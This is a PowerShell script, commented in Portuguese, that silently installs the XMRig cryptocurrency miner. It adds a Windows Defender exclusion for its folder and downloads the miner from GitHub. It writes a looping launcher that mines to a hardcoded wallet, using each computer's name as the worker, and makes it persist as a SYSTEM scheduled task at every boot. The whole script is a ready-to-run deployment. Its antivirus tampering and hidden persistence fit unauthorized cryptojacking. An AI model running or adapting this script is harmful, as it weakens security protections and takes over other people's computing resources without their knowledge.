# 1. Parar tarefa e processo anteriores (caso existam)
Stop-ScheduledTask -TaskName "XMRig_Miner" -ErrorAction SilentlyContinue
Stop-Process -Name "xmrig" -Force -ErrorAction SilentlyContinue
Start-Sleep -Seconds 2

# Apagar ZIP anterior, caso exista
if (Test-Path "C:\xmrig") {
    Remove-Item "C:\xmrig" -Recurse -Force
}
# 2. Criar pasta C:\xmrig e liberar no Windows Defender
$d = "C:\xmrig"
$z = "$d\xmrig.zip"
New-Item -ItemType Directory -Path $d -Force | Out-Null
Add-MpPreference -ExclusionPath $d -ErrorAction SilentlyContinue

# 3. Baixar e extrair o XMRig v6.27.0 (Windows x64)
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Invoke-WebRequest -Uri "https://github.com/xmrig/xmrig/releases/download/v6.27.0/xmrig-6.27.0-windows-x64.zip" -OutFile $z
Expand-Archive -Path $z -DestinationPath $d -Force
Get-ChildItem "$d\xmrig-*" -Directory | ForEach-Object {
    Move-Item "$($_.FullName)\*" $d -Force
    Remove-Item $_.FullName -Recurse -Force
}
Remove-Item $z -Force

# 4. Gerar minerar.bat otimizado para PCs com pouca RAM (4 GB) e worker automático
$wallet = "4Anf57gBYFudBmWYmjSyfKh7hRz1DdiGgTLzXnxGR5zybUpBAxjSjy7DATHkAEGet9VQaLrBEo7pSCdsfaXY8C1i2c554KD+10000"
$worker = $env:COMPUTERNAME

$batContent = @"
@echo off
cd /d C:\xmrig
:loop
xmrig.exe -o pool.hashvault.sh:443 --tls -u $wallet -p $worker --threads=3 --cpu-priority=2 --randomx-mode=light --donate-level=1 --log-file=C:\xmrig\xmrig.log
timeout /t 10 /nobreak >nul
goto loop
"@
Set-Content -Path "$d\minerar.bat" -Value $batContent -Encoding ASCII

# 5. Registrar Tarefa Agendada em segundo plano (inicia com o Windows como SYSTEM)
$a = New-ScheduledTaskAction -Execute "$d\minerar.bat" -WorkingDirectory $d
$t = New-ScheduledTaskTrigger -AtStartup
$p = New-ScheduledTaskPrincipal -UserId "NT AUTHORITY\SYSTEM" -LogonType ServiceAccount -RunLevel Highest
$s = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit (New-TimeSpan -Days 0) -RestartCount 3 -RestartInterval (New-TimeSpan -Minutes 1)

Register-ScheduledTask -TaskName "XMRig_Miner" -Action $a -Trigger $t -Principal $p -Settings $s -Force | Out-Null
Start-ScheduledTask -TaskName "XMRig_Miner"

# 6. Aguardar 20 segundos e validar inicialização no log
Start-Sleep -Seconds 20
Write-Host "Worker registrado como: $worker" -ForegroundColor Green
Get-Content "$d\xmrig.log" -Tail 15

exit